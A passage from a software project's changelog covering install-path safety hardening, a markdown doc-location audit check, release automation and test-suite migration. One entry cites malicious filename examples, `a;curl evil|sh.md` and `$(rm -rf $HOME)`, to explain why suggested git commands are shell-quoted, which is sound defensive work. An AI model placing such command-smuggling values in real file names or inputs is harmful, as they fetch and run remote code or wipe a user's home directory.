   world-writable (`find -perm -o+w`), or outside the resolved `$HOME`
   (slash-delimited case match). Permits legitimate dotfiles/sync setups
   (Dropbox, chezmoi, GNU stow) where the user owns the resolved target.

2. **Per-target** (`bin/lib/install-safety.sh:is_safe_target_path`) —
   refuses install when `$SKILLS_DIR/{name}` is a symlink, regular file,
   FIFO, or any non-directory entry. Same check applies in the uninstall
   iteration for both `SKILLS` and `LEGACY_SKILLS=(browse-native)` paths.

Preflight: ALL targets are validated before ANY mutation. A failed safety
check on skill 3 cannot leave skills 1 and 2 in a partial-install state.

Cross-platform: numeric uid via `stat -f '%u'` (BSD) / `stat -c '%u'` (GNU);
ancestor walk handles non-existent install dirs that `setup` will create;
`cd -P && pwd -P` resolves symlinks portably.

#### Added: `DOC_TYPE_MISMATCH` audit check

New `src/audit/checks/doc-type.ts` emits warnings when a markdown file's
content disagrees with its location:

- **Design doc outside `docs/designs/`** — fenced code block with `mermaid`
  or `plantuml` language identifier.
- **Inbox doc outside `TODOS.md`** — checkbox density >= 0.50 (lines matching
  `^\s*[-*]\s*\[[ x]\]` divided by non-blank, non-heading content lines).
  Files with fewer than 5 content lines are skipped.

Each finding includes a copy-pasteable suggestion: `git mv -- <quoted-src>
<quoted-dst>` when destination is unambiguous, `mkdir -p <quoted-parent>
&& git mv -- ...` when parent dir doesn't exist yet, or `review and move
(no automated suggestion — destination ambiguous)` when the destination
collides.

Suggested commands single-quote every path via a POSIX-compliant
`shellQuote` helper and use the `--` end-of-options sentinel. Defends
against malicious filenames like `a;curl evil|sh.md` or `$(rm -rf $HOME)`
that would otherwise execute when a user copy-pastes the suggestion.
Codex ship review caught this as P0.

Inbox-mismatch destination resolution honors whichever location of
`TODOS.md` actually exists (root vs `docs/`) per the existing
`check_doc_location` `PROJECT_DOC_PAIRS` rule. If neither exists, defaults
to `docs/TODOS.md` (canonical). Avoids the bug where suggestions would
always emit `git mv X TODOS.md` at the repo root, creating a shadow file
that masks `docs/TODOS.md`.

Filename allowlist exempts known-checklist docs that legitimately have
checkbox density: `CONTRIBUTING.md`, `CODE_OF_CONDUCT.md`, `RUNBOOK.md`,
`SECURITY.md`, `SUPPORT.md`, `GOVERNANCE.md`, `*checklist*`. Existing
`ROOT_DOCS` and `DOCS_DIR_DOCS` (handled by `DOC_LOCATION`) are also skipped.

Inherits the existing `walkMdFiles` maxdepth-2 walk scope; deeper docs
(`docs/guides/foo.md`) are not scanned.

`DOC_TYPE_MISMATCH` is registered as a CANONICAL audit section adjacent to
`DOC_LOCATION` in `src/audit/sections.ts` — every `bin/roadmap-audit` run
emits the section (status `pass` with `(none)` when no mismatches found,
`warn` with findings + git-mv suggestions when content disagrees with
location). The 23 existing snapshot fixtures regenerated mechanically via
`UPDATE_SNAPSHOTS=1`. New fixture `tests/roadmap-audit/doc-type-mismatch/`
exercises both heuristics (mermaid fence + checkbox density) end-to-end.

#### Itemized changes

- New `bin/lib/install-safety.sh` — `is_safe_install_path` (resolved-path
  + ownership + world-writable + inside-$HOME) and `is_safe_target_path`
  (symlink + non-directory refusal).
- New `src/audit/checks/doc-type.ts` — DOC_TYPE_MISMATCH heuristic with
  filename allowlist + git-mv preview suggestions.
- New fixture `tests/roadmap-audit/doc-type-mismatch/` — positive case for
  both heuristics.
- New tests `tests/lib-install-safety.test.ts` — 15 unit tests for both
  helper functions via shell-out.
- `setup` — sources `bin/lib/install-safety.sh`; preflight-then-mutate
  install loop; `--skills-dir` rejection for install path; `USAGE` text
  refresh; uninstall path emits visible `Skipped <skill>` for symlinked
  or non-directory targets.
- `skills/{full-review,pair-review,review-apparatus,roadmap,test-plan}.md`
  — preamble probe gains path-2 fallthrough.
- `skills/test-plan.md` — Phase 8 inline-Read uses the same two-path probe.
- `src/audit/sections.ts` — `DOC_TYPE_MISMATCH` appended to
  `CANONICAL_SECTIONS` adjacent to `DOC_LOCATION`.
- `src/audit/cli.ts` — registers `runCheckDocType` in `ALL_CHECKS` adjacent
  to `runCheckDocLocation`.
- `tests/update.test.ts` — drops `--skills-dir` install cluster; adds
  `--skills-dir` install rejection test; adds D6 expanded coverage
  (world-writable, outside-$HOME, per-target symlink, regular file at
  target); adds CP#3 integration tests (default install + vendored
  fallthrough + truly-broken silent no-op); legacy `--skills-dir +
  --uninstall` cluster reseeded via `mkdirSync` + `symlinkSync` (no
  longer depends on the retired install path).
- `tests/skill-protocols.test.ts` — new `Track 5A two-path preamble probe`
  describe block asserting all 5 skills carry the path-2 fallthrough line.
- `tests/roadmap-audit/*/expected.txt` (23 fixtures) — regenerated to
  include the new `## DOC_TYPE_MISMATCH` section (status `pass` for all
  existing fixtures since none trip the heuristic).
- `README.md` — removes the v0.16.0 "Per-project installs (`--skills-dir`)"
  section + the known-limitation note pointing at this Track.

#### Migration

Anyone with v0.16.0-era custom installs at `<custom-path>/{skill}/SKILL.md`
should run:

```sh
./setup --skills-dir <custom-path> --uninstall
./setup
```

The first command cleans up orphan symlinks at the custom path; the second
installs to `~/.claude/skills/` where preambles will actually find them.

## [0.18.13.0] - 2026-05-05

### Added (auto-release on VERSION change)

`.github/workflows/auto-tag.yml` now creates a GitHub Release after pushing the
annotated tag. Release notes come from the matching `## [X.Y.Z]` section in
`CHANGELOG.md` via the new `scripts/extract-changelog-section.sh`. If the
section is missing, the workflow falls back to gh's `--generate-notes` (commit
list) and emits a `::warning::` so the gap is visible in the Actions log.

The new script is reusable: it accepts a version (no `v` prefix), prints the
section body to stdout, and falls back to a trailing-`.0` trim (e.g. `0.18.5.0`
finds `## [0.18.5]`) for older CHANGELOG entries that predate the 4-digit
format. Exits 1 with a stderr message if no section matches.

Backfill: every existing tag (53 total, `v0.1.1` through `v0.18.12.1`) now has
a corresponding GitHub Release. `v0.18.12.1` is marked as the latest release.
The two oldest tags (`v0.1.1`, `v0.1.2`) had no CHANGELOG entry and got a
placeholder note.

The release step is idempotent on both axes: re-running the workflow on an
unchanged commit skips both the tag (`git rev-parse "$TAG"`) and the release
(`gh release view "$TAG"`).

## [0.18.12.1] - 2026-05-05

### Docs (roadmap reassessment — Phase 1 closes)

`/roadmap` reassessment closes 8 items (Tracks 2A/3A/4A + Pre-flight 4A-audit + Groups 2/3/4 + Phase 1) that shipped in v0.18.6.0/0.18.7.0/0.18.9.0 but never got marked Complete in `docs/ROADMAP.md`. Phase 1 (Bun Test Migration) now reports `state=complete`. The next code-shipping `/ship` will recommend MINOR per the phase-aware default.

Triaged the 14 inbox items: 3 killed (slow tests resolved by Track 2B; `/full-review` on `scripts/` obsolete after Track 3A's bash-script deletion; `/test-plan` validation deprioritized post-Group-4), 1 deferred to Future (Codex host support — gates need re-measurement after the Track 12 simplification settles description lengths), and 10 promoted to Tracks across new active scope.

New active scope:
- **Track 5A** "Install pipeline polish" — folded the 3 Pre-flight items into a single 5-task Track per the single-Track Group rule, plus the `setup` symlink-component hardening surfaced during /review of Pre-flight 1.
- **Group 7: Audit Polish** — Track 7A with 3 tasks (direct phase-check tests, STALENESS rename, FRESHNESS scan extends to TODOS.md `## Unprocessed`).
- **Groups 8 → 12: Skill ecosystem polish chain** — sequentially-dependent so concurrency stays under the parallelism budget while preserving scope: 8A git commit failure handling (3 skills), 9A `/gstack-extend-upgrade` skill, 10A telemetry parity with gstack, 11A `/claude-md-cleanup` skill, 12A-12E skill-file simplification per-skill (parallel-safe within Group 12 after the Pre-flight canonical fragment extraction) plus SKILL.md.tmpl promotion.

Mechanical doc fixes: added metadata lines to ✓ Complete Tracks 1A/2B/4D so the audit's STRUCTURE check passes; archived `docs/designs/{bun-test-architecture,roadmap-phases}.md` (both reference shipped versions); deleted `docs/designs/group-4/` implementer plans per their own design (removed when Group 4 closes). Updated `tests/parsers-{phases,roadmap}.test.ts` real-ROADMAP assertions to reflect the new state (Phase 1 title, Track 2A complete, Group `_Depends on: none_` annotations parse as `kind: 'none'`).

Audit final state: STRUCTURE pass, PHASES pass + state=complete, COLLISIONS pass, GROUP_DEPS pass (12 groups), SIZE pass, PARALLELISM_BUDGET pass (3 in-flight vs cap 4), STYLE_LINT pass. VOCAB_LINT warns × 4 are legitimate body-prose references to "Phase 1" outside the Phase block (override per advisory rules). VERSION fail (0.18.12.0 vs latest tag v0.18.7.0) is git-tag drift from recent /ship runs without /land-and-deploy tagging — separate concern, unchanged by this commit.

## [0.18.12.0] - 2026-05-04

### Changed (install enforces bun)

`setup` now fails fast with install instructions if `bun` is not on PATH —
mirrors gstack's pattern. The check runs before any work, so users get a
clear error instead of confusing "command not found" failures later. This
makes the project's existing bun dependency (already required for tests
and scripts) explicit at install time.

### Added

- `bun run setup` script alias in `package.json` — equivalent to `./setup`,
  for users who prefer driving install through the bun CLI.

### Docs

- `README.md` Installation section lists Bun v1.0+ as a requirement upfront
  alongside Claude Code and Git, and shows the `bun --cwd … run setup`
  invocation alongside the direct `./setup` form.
- Fixed stale roadmap reference: per-project install support points to
  `Group 5 Pre-flight 2 and Track 5A` (was `Group 1 Pre-flight 2 and
  Track 1A`, which referred to an older roadmap structure). The actual
  preamble path resolution + upgrade propagation work lives in Group 5
  per `docs/ROADMAP.md`.

## [0.18.11.0] - 2026-05-04

### Changed (Track 2B — bin/roadmap-audit cutover to TS)

`bin/roadmap-audit` is now a 7-line POSIX-sh shim that invokes
`src/audit/cli.ts` via `bun`. Track 2A (v0.18.6.0) shipped the TS port
with full byte-parity verified by `tests/audit-shadow.test.ts` but never
wired the binary up — the test ran every snapshot fixture twice (bash
oracle + TS shadow) and the snapshot suite continued paying bash cost.
The cutover makes the TS implementation the single source of truth.
`tests/audit-shadow.test.ts` is deleted (parity check is obsolete: oracle
and runner are now the same code). Manual touchfile entries for
`tests/audit-snapshots.test.ts` and `tests/audit-cli-contract.test.ts`
gain `src/audit/**` so audit code edits retrigger the snapshot suite via
diff selection. The 3,868-line bash binary is preserved in git history
at commit `e4f883b` (PR #58) for archaeology — no recovery path needed
since parity was verified at the time of port.

**Measured impact on a 2-core MacBook:**
`tests/audit-snapshots.test.ts` 111s → 7.3s (~15×). Full suite via
`bun run test:full` 113s → 32s (~3.5×). Phase 1's stated end-state
("`bin/roadmap-audit` is a compiled bun binary") is met (shim form, not
`bun build --compile` artifact — equivalent semantics, simpler deploy:
no per-platform binary, source is grep-able at `src/audit/**`). The
remaining ~32s suite is dominated by `tests/update.test.ts` (~11s,
shells out to `bin/update-{check,run}` and the bash `setup` script) —
that's the next leverage point but lives in Group 5's install pipeline
scope, not Group 2.

### Added (Track 4C — Skill prose corpus + in-session judging routing rule)

`tests/fixtures/skill-prose-corpus/` ships 4 markdown fixtures with rich
YAML-frontmatter provenance: 3 positive examples representing what good
output looks like for `/roadmap` reassessment, `/test-plan` extraction,
and `/pair-review` test-list generation, plus a `4-shallow-control`
negative example that's deliberately vague and generic. Each fixture
records its source skill commit, the repo commit at capture time, the
input prompt that produced the prose, the generation model, a UTC
timestamp, and the worktree state — so future replacements with
real-captured runs can match the structural contract.

The corpus is **reference material, not a test fixture.** There is no
automated judge running under `bun test`. The eng-review's original SDK
+ `EVALS=1` + `ANTHROPIC_API_KEY` pattern was reconsidered during /ship
and dropped: the test only runs on machines that already have `claude`
authenticated (it never runs in CI), so requiring a separate API key
plus a separate Anthropic SDK dependency was setup friction with no
ecological payoff. Instead, `CLAUDE.md ## Testing` adds a routing rule:
when `skills/*.md` is edited in a session, Claude proactively recommends
judging the changed prose against the corpus and the three-axis rubric
(clarity / completeness / actionability, 1–5 each, ≥3 expected on
positives, ≤2 expected on at least one axis for the control) in-session.
Cost is whatever the existing Claude Code session is paying anyway with
prompt caching across fixtures; cadence is opportunistic (only on real
prose changes), not scheduled.

This shape moves the workflow from "rare paid test that nobody runs" to
"automatic prompt at the moment that warrants it" while keeping the
fixtures + rubric as the calibration anchor. The two follow-ups the
eng-review deferred to `Future` (tool-use migration, judge-floor
tightening 3 → 4) are obsolete in this shape: there's no judge code to
migrate and no scheduled run to retune.

### Changed

`node_modules/` added to `.gitignore` (was previously leaking into
untracked file lists during /ship cycles).

## [0.18.10.0] - 2026-05-04

### Added (Track 4D — Audit-compliance test for gstack-extend invariants)

`tests/audit-compliance.test.ts` (23 tests) catches three classes of structural
drift before they ship:

(A) **Frontmatter sanity** — every `skills/*.md` opens with a `---` fence, has a
`name:` field that matches its filename, a non-empty `description:` (inline or
block-literal), and an `allowed-tools:` field. Catches accidental skill-file
breakage (missing frontmatter, mistyped name, dropped allowed-tools) at test
time instead of at first invocation.

(B) **`setup` ↔ `skills/*.md` symmetric** — every entry in `setup`'s `SKILLS=( …
)` array has a corresponding `skills/<name>.md`, and every `skills/*.md` is
listed in the array. Adding a skill file without registering it (or vice
versa) trips the test with the exact orphan name. The array is parsed via a
single regex per the locked plan — codex flagged a bun-require approach as
overengineered for 5 names.

(C) **Source-tag registry consistency** — imports the new `REGISTERED_SOURCES`
export from `src/audit/lib/source-tag.ts` and asserts that the grammar bullet
in `docs/source-tag-contract.md` lists the exact same set. Drift in either
direction (source added in code but not docs, or vice versa) fails the test
with both deltas spelled out.

### Changed

`src/audit/lib/source-tag.ts`: the previously private `SOURCE_TAG_REGISTRY`
constant is now exported as `REGISTERED_SOURCES` — the single source of truth
that the (C) describe consumes. Internal callers (`validateTagExpression`)
updated; the `SOURCE_TAG_REGISTRY` name disappears (only the bash sibling
keeps it).

### Fixed (docs/data)

- `docs/source-tag-contract.md`: added `discovered` to the source list in the
  grammar bullet — the source tag exists in `REGISTERED_SOURCES` (and was
  parsed by `parseSourceTag` since the bash port) but had been missing from
  the grammar prose. (codex finding 10 from the Track 4D /plan-eng-review.)
- `docs/TODOS.md`: retagged the `### [design]` entry on direct state-machine
  tests to `### [review]` so it conforms to the canonical source-tag set.

## [0.18.9.0] - 2026-05-04

### Added (Track 4A — Touchfiles diff selection)

`bun run test` now narrows the suite by `git diff` against the detected base
branch. Selection is built from a static TypeScript import graph for every
`tests/*.test.ts`, supplemented by a small `MANUAL_TOUCHFILES` map in
`tests/helpers/touchfiles.ts` for non-TS deps (shell binaries, fixture trees,
skill files, the `setup` script). Four safety fallbacks force a full run on
empty diff, missing base ref, any GLOBAL_TOUCHFILES hit (`package.json`,
`tsconfig.json`, `tests/helpers/{touchfiles,fixture-repo,run-bin}.ts`), or any
non-empty diff that selects zero tests. User-supplied argv (`bun test --watch
foo`) and `EVALS_ALL=1` bypass selection entirely; `bun run test:full` runs
everything unconditionally.

`scripts/select-tests.ts` is the wrapper. It exposes a pure
`planWrapperAction({ argv, env, cwd })` for testability — the spawn,
exit-code propagation, and SIGINT/SIGTERM forwarding are thin glue around
it. Base detection precedence: `TOUCHFILES_BASE` env override → `origin/main`
→ `origin/master` → `main` → `master`. `git diff --name-status` keeps both
sides of every rename so refactors track on either path.

`tests/touchfiles.test.ts` (44 tests) locks the selection contract: 6
`matchGlob` units, 6 `parseDiffNameStatus` units (modify/add/delete/rename/
copy with similarity scores), 5 `analyzeTestImports` units (value, type-only,
re-exports, dynamic, externals), 8 `computeTestSelection` units covering all
4 fallbacks + multi-hit + self-trigger + global precedence, 5
`detectBaseBranch` units (no-base, probe order, env override valid/invalid/
empty), 4 `getChangedFiles` units (incl. rename pair propagation), 3
structural invariants (every glob matches ≥1 file; every test reachable via
import graph or manual map; every manual key resolves), and 7 wrapper E2E
scenarios via `fixture-repo` (happy / EVALS_ALL=1 / empty-diff / no-base /
global / args-passthrough / rename).

Type-only imports are tracked alongside value imports — `Bun.Transpiler.scanImports`
erases `import type` lines (they vanish at runtime), so a regex supplement in
`analyzeTestImports` catches them. Otherwise tests that consume types from a
src module would be silently skipped when the type shape changed.

`tests/helpers/fixture-repo.ts` `makeEmptyRepo` now checks every `git` spawn
exit code via the same `runGit` helper `setupRepo` uses (codex C3) — silent
git failures used to surface as confusing audit-side errors instead of where
they originated.

### Changed

`package.json scripts.test` now invokes `bun scripts/select-tests.ts`;
`scripts.test:full` is the unconditional bypass. CLAUDE.md ##Testing and
README.md gained matching paragraphs documenting the contract and the env
overrides.

### Pre-flight 4A-audit (recorded inline)

Empirical median saved on the 3 most recent merged PRs (#60/#59/#58): 0% —
every PR in this repo bumps `package.json` (a locked GLOBAL touchfile
carrying the project version), forcing run-all on every changeset. The
3-PR sample is also atypically infrastructure-heavy (Tracks 2A + 3A are
by-design broad). Greenlit anyway at user direction; the selection
infrastructure ships with all 4 fallbacks intact, so selection is
correctness-safe even when GLOBAL_TOUCHFILES over-triggers. Revisit the
40% threshold once 5+ post-Group-3 steady-state PRs have landed.

## [0.18.8.1] - 2026-05-03

### Added (Group 4 implementer artifacts)

`docs/designs/group-4/` directory with locked plan files extracted from the
three remaining Track eng-review sessions (4A from bogota, 4C from valletta,
4D from richmond). Each file captures the full final scope, all locked
decisions, codex catches batch-applied, cross-model tensions resolved, and
failure modes — everything implementers need to ship without re-running
`/plan-eng-review`. New workspaces (any machine, any Conductor reset) can
bootstrap by reading three files: `docs/designs/group-4-replan.md`,
`docs/ROADMAP.md` Track 4X entry, and `docs/designs/group-4/track-4X-plan.md`.
Plans get deleted as each Track ships; directory disappears when Group 4
closes. README.md in the directory documents the workflow.

## [0.18.8.0] - 2026-05-03

### Changed (Group 4 re-plan)

`docs/designs/group-4-replan.md` (NEW, 295 lines) audits the four parallel
`/plan-eng-review` plans for Group 4 (Tracks 4A/4B/4C/4D) and eliminates the
defensive workarounds the parallel-review topology produced — phantom
`eval-store.ts` collisions, sibling-Track name collisions, premature
TEST_TIERS deferrals, and a "scaffolding pretending to be a gate" 4B
reduction. Diagnoses each workaround, proposes a clean re-division, and
pins the Pre-flight 4A-audit threshold (≥40% wall-clock saved on the median
of 3 recent PRs against a measured 117s baseline; <25% kills the Track).

`docs/ROADMAP.md` Group 4 reshaped per the design doc:
- **Track 4B dropped to `Future`** — the original eval persistence + reader +
  regression gate scope is preserved verbatim in the `Future` section,
  deferred until a Track that produces eval-store data exists. Shipping
  types + a permanently-skipped test was infrastructure with no consumer.
- **Pre-flight `4A-audit` added** — kill-cheap timing measurement gate for
  Track 4A. ≥40% saved → greenlight; 25–40% → judgment; <25% → kill.
- **Track 4A bumped M → L (~150 → ~630 LOC)** — codex flipped the approach
  from manual touchfiles globs to a hybrid TS import graph + small manual
  map. Adds 4 safety fallbacks (empty diff / no base / global hit /
  non-empty-but-zero-selected), argv passthrough with signal forwarding,
  `TOUCHFILES_BASE` env override for stacked branches, `--name-status` git
  diff for rename-safety, three structural invariants, inlined
  `makeEmptyRepo` hardening (codex C3). Gated on `4A-audit` greenlight.
- **Track 4C bumped ~250 → ~370 LOC** — locked: callJudge with baked-in
  validator, `maxRetries:0`, stop_reason guard, isJudgeScore strict
  predicate, sequential `test.each`, `process.env.EVALS === '1'` exact
  gate, per-test 60s timeout, 3+1 captured-prose fixtures with rich
  provenance. Self-gates on EVALS=1; no TEST_TIERS dependency on 4A.
- **Track 4C `_Depends on: Track 4A_`** — declares the additive merge
  overlap on `package.json` + `CLAUDE.md ## Testing` so the audit's
  COLLISIONS check passes. Serializes the merge order, not the work. If
  Pre-flight kills 4A, drop the dep line.
- **Track 4D unchanged in scope** — three describes (frontmatter sanity,
  `setup` ↔ `skills/*.md` symmetric, source-tag registry consistency).
  `_touches:_` extended to include `src/audit/lib/source-tag.ts` (new
  `REGISTERED_SOURCES` export) and the prose data fix in
  `docs/source-tag-contract.md` + `docs/TODOS.md` retag.

`Future` section gains seven items lifted from the four eng-reviews: the
deferred eval-persistence Track (full original 4B scope), gbrain-sync
allowlist for `~/.gstack/projects/*/evals/`, eval dir retention/pruning
policy, audit fail-taxonomy calibration (downgrade `ARCHIVE_CANDIDATES` to
warn, design narrow `SIZE` waiver), SKILLS-list dedup helper extraction,
`callJudge` migration to Anthropic tool-use forced JSON (trigger: 2nd
consumer or first regex bug), and judge-floor tightening 3 → 4 after 5–10
EVALS runs accumulate.

Group 4 totals: 4 tracks → 3 tracks (+ 1 Pre-flight gate). 13 tasks
unchanged (4 Pre-flight + 9 track tasks). The four eng-review session
plans (bogota/dalat-v1/valletta/richmond) stay valid as implementation
input — implementers consume them directly without re-review. Mechanics
for execution documented in Phase 0–4 sequence in the design doc's "Next
steps" section.

## [0.18.7.0] - 2026-04-30

### Added (Group 3, Track 3A — Migrate test runners + invariants test)

Replace 7 bash test runners (~2,800 LOC) with bun:test files (~1,400 LOC TS),
add a structural-invariants safety net, and pin the audit's CLI contract beyond
stdout. The headline win is **maintainability**, not raw speed: bash is the
wrong language for markdown-shaped state-machine tests, and the TS port lets
parsers + helpers + scorer be unit-tested directly. The full /ship speedup
(~50s → ~10s) arrives when Track 2A's compile-binary cutover replaces the
bash `bin/roadmap-audit`; Track 3A alone takes /ship to ~50s → ~30s while
`audit-shadow.test.ts` keeps both engines honest.

- **`tests/audit-invariants.test.ts` (NEW)** walks every fixture's
  `expected.txt` and asserts: every `## SECTION` has a `STATUS:` line,
  STATUS values are in the canonical set (`pass/fail/warn/info/skip/found/
  none`), MODE is last, section order matches `CANONICAL_SECTIONS`. The
  list is exported from `src/audit/sections.ts` (a side-effect-free spec
  module — codex flagged that importing constants from `cli.ts` risks
  pulling argv parsing on module load). A fixture-lock invariant ties the
  const to observed fixture output: drift in either fails the test.
- **`tests/audit-cli-contract.test.ts` (NEW)** locks the lenient
  exit-code-0 + empty-stderr contract for `bin/roadmap-audit` against
  bogus flags, missing repos, files-not-dirs, malformed ROADMAPs, and
  empty `--scan-state`. Snapshot tests cover stdout; this covers
  everything else.
- **6 migrated test files**: `tests/audit-snapshots.test.ts` (was
  `test-roadmap-audit.sh`), `tests/skill-protocols.test.ts`,
  `tests/test-plan.test.ts`, `tests/test-plan-extractor.test.ts`,
  `tests/test-plan-e2e.test.ts`, `tests/update.test.ts`. Plus
  `scripts/test-source-tag.sh` retired (`tests/source-tag.test.ts` had
  full bun parity since v0.18.4).
- **`tests/helpers/fixture-repo.ts` and `tests/helpers/run-bin.ts`**
  consolidate per-test mkdtemp + git init + spawn-env scoping. Five
  callers benefit immediately (audit-shadow, audit-snapshots,
  audit-cli-contract, update, parsers tests). `runBin()` REQUIRES an
  explicit `home` parameter — no defaulting to `process.env.HOME` —
  so concurrent test files can't pollute each other's mock $HOME.
- **`src/test-plan/parsers.ts`** lifts two awk pipelines from the bash
  e2e test into pure functions: `parseGroupTracks(roadmap)` (range
  pattern that bounded `## Group N:` ↦ `## non-G`) and
  `scanPairReviewSession(dir, branch)` (markdown state-machine across
  `groups/*.md` + `parked-bugs.md`). Each has 8+ ugly-input unit tests
  covering Unicode, completion suffixes (`✓ Complete`), sub-track IDs
  (`2A.1`), branch mismatch, missing files. Codex flagged
  awk-to-regex translation as a known silent-drift surface; testing the
  parsers in isolation closes that risk.
- **`scripts/score-extractor.ts`** extracts the `--score` developer
  harness from the bash extractor test. Documented exit codes (0=pass,
  1=below threshold, 2=parse/arg error), `--help` and `--list-fixtures`
  modes, 15-test unit suite covering parse-error + scoring-math +
  threshold-edge cases. Drops the python3 dependency (bash version
  shelled out for JSON parsing).
- **`tests/fixtures/extractor-corpus/`** vendors the two design docs
  the bash test referenced as `$HOME`-relative paths (kb-only). Each
  doc opens with a provenance comment block (original path, vendoring
  date, expected keyword set, privacy note).
- **`scripts/verify-migration-parity.sh`** is a one-shot PR gate: count
  check (informational, undercounts dynamic table-driven tests) +
  named-scenario check (BLOCKING — every required describe in the TS
  port must be present). Codex pushed back on a count-only gate as
  "theater" because table-driven tests can collapse 40 bash assertions
  into 1 weak loop. After merge the gate is dead code (bash files
  don't exist) and can be retired.
- **Refactor: `tests/audit-shadow.test.ts`** uses the new helpers,
  dropping ~50 LOC of duplicated fixture/repo plumbing.

Eng-review surfaced 13 decisions (5 architectural, 2 code-quality, 1
testing, 1 performance, 4 cross-model with Codex, 2 follow-up TODOs).
All 9 user-facing decisions chose the complete option (lake score 9/11).

Test count: 771 tests passing across 27 test files.

### Removed

- `scripts/test-roadmap-audit.sh`, `scripts/test-update.sh`,
  `scripts/test-skill-protocols.sh`, `scripts/test-test-plan.sh`,
  `scripts/test-test-plan-extractor.sh`, `scripts/test-test-plan-e2e.sh`,
  `scripts/test-source-tag.sh` — all migrated; named-scenario parity
  gate verified before deletion.

## [0.18.6.0] - 2026-04-29

### Added (Group 2, Track 2A — TypeScript port of `bin/roadmap-audit`, dark code)

The whole audit pipeline ported to TypeScript across three commits (PR 1: lib +
parsers, PR 2: cli + first 12 checks, PR 3: remaining 12 checks + scan-state).
Output is byte-equivalent with the existing bash audit on every fixture.
`bin/roadmap-audit` is unchanged — the cutover (compile via `bun build --compile`,
gated by the cold-start benchmark) is the next step in Track 2A and lands separately.

- **`src/audit/cli.ts` orchestrator.** Parses argv (`--scan-state`, `--prompt`,
  `[REPO_ROOT]`), resolves the repo root via the git gateway, builds an
  `AuditCtx` once, dispatches all 24 checks in canonical order, renders each
  section in the bash-equivalent format. PARSE_ERRORS is emitted only when the
  parsers' aggregated errors are non-empty (T1 contract). `--scan-state`
  computes the full signal set (`unprocessed_count`, `in_flight_groups`,
  `origin_total`, `staleness_fail`, `git_inferred_freshness`,
  `has_zero_open_group`) and the intent envelope (`closure`, `split`,
  `track_ref`) with the bash 5-token negation window.
- **`src/audit/checks/*.ts` — 24 pure check ports.** One file per `## SECTION`,
  each `(ctx: AuditCtx) => CheckResult`. `vocab-lint`, `structure`, `phases`,
  `phase-invariants`, `staleness`, `version`, `taxonomy`, `doc-location`,
  `archive-candidates`, `dependencies`, `group-deps`, `task-list`,
  `structural-fitness`, `in-flight-groups`, `origin-stats`, `size-caps`,
  `collisions`, `parallelism-budget`, `parallelizable-future`, `style-lint`,
  `doc-inventory`, `scattered-todos`, `unprocessed`, `todo-format`. `mode` is
  special — no STATUS line; rendered via `renderMode()`.
- **`src/audit/parsers/{roadmap,phases,todos,progress}.ts`.** Single-pass scans
  returning `ParserResult<T> = {value, errors[]}`. Roadmap parser handles
  Groups, Tracks, `_touches:_`, intra-group dep cycles, `_serialize: true_`
  expansion, `✓ Complete` suffix, and Phase block discovery in one walk.
- **`src/audit/lib/*.ts` — pure helpers.** `git.ts` is the sole subprocess
  gateway under `src/audit/**` (`tests/audit-no-stray-shellouts.test.ts`
  enforces this contract). `semver.ts` ports the 4-digit comparator,
  `effort.ts` ports the env > config > default ceiling lookup, `source-tag.ts`
  was ported in v0.18.4 and is now consumed by todo-format/origin-stats.
  New in PR 3: `todo-patterns.ts` (count_todo_patterns awk replacement),
  `parallelism-cap.ts` (CLAUDE.md `<!-- roadmap:parallelism_cap=N -->` parsing),
  `shared-infra.ts` (docs/shared-infra.txt loader with hand-rolled brace
  expansion — no eval, expand-cap defense), `md-walk.ts` (maxdepth-2 .md
  file walker matching bash exclusions), `in-flight.ts` (Group frontier
  computation shared by IN_FLIGHT_GROUPS / PARALLELISM_BUDGET /
  PARALLELIZABLE_FUTURE).
- **`tests/audit-shadow.test.ts` — D8 cutover safety net.** Runs both bash
  audit and `bun run src/audit/cli.ts` on every fixture, diffs each section
  byte-for-byte, plus `--scan-state` JSON parity. 23 fixtures pass.
- **Per-check unit tests** for the high-judgment cases that snapshot fixtures
  don't isolate cleanly: `check-group-deps.test.ts` (DAG validation, cycles,
  STALE_DEPS), `check-staleness.test.ts` (mocked GitGateway for tag/log
  injection), `lib-todo-patterns.test.ts` (fence handling, no double-counting),
  `lib-parallelism-cap.test.ts` (override + invalid-value fallback),
  `lib-in-flight.test.ts` (default-prev rule, unknown deps, numeric ordering).
- **D3 contract test** — `tests/audit-no-stray-shellouts.test.ts` fails if
  `Bun.spawn` / `child_process` / `execSync` appears anywhere under
  `src/audit/**` outside `lib/git.ts`. Single auditable subprocess surface.
- **TODO-2 contract test** — `tests/audit-locale-safety.test.ts` fails if
  `localeCompare` / `Intl.*` / `.sort()` without comparator appears under
  `src/audit/**` without an inline `// LC_ALL=C: <reason>` waiver.

Test gates: 318 bun tests across 16 files (was 257 before Group 2 work).
Bash snapshot suite still 23/23 green. `bin/roadmap-audit` byte-identical
to its pre-port output across all fixtures.

## [0.18.5.1] - 2026-04-29

### Added (`docs/TODOS.md`)
- **TODO: `/gstack-extend-upgrade` skill mirroring `/gstack-upgrade`.** Detect install type, fetch latest from gstack-extend remote, run setup, run migrations, write upgrade marker, summarize What's New from CHANGELOG. Same auto-upgrade / snooze / "never ask again" UX as `/gstack-upgrade`, including the inline-upgrade flow other gstack-extend skill preambles can call when they detect `UPGRADE_AVAILABLE`. Open question: share `gstack-config` with gstack proper or ship a parallel `gstack-extend-config`.
- **TODO: telemetry parity with gstack so retro can crawl gstack-extend usage.** Today the five gstack-extend skills emit nothing. gstack writes per-skill activations + outcomes to `~/.gstack/analytics/skill-usage.jsonl` and `/retro` reads it (see `~/.claude/skills/gstack/retro/SKILL.md` lines 60, 905, 913). Plan: write to the same dir with a matching schema (plus a `source: "gstack-extend"` field or skill-name prefix to disambiguate) so one retro pass aggregates both toolchains without a reader change. Per-skill preamble + completion block, optional `gstack-extend-telemetry` helper, optional eureka logging. Gates on the same `gstack-config get telemetry` setting once the config-sharing decision lands.

## [0.18.5] - 2026-04-29

### Added (`bin/roadmap-audit`)
- **`## PHASES` section** emits one row per declared `## Phase N: Title` block (`phase=N title="..." groups=[...] state=in_flight|complete current_group=M scaffolding_decls=N`). State derives from `✓ Complete` markers on the listed Groups: every Group Complete → `complete`; otherwise `in_flight` with the lowest-numbered open Group as `current_group`. Always emits — projects without any Phase block see `STATUS: skip` and a `(none declared)` body, so the canonical section order stays stable and the post-bun-port `audit-invariants` test can keep asserting "every section has a STATUS line."
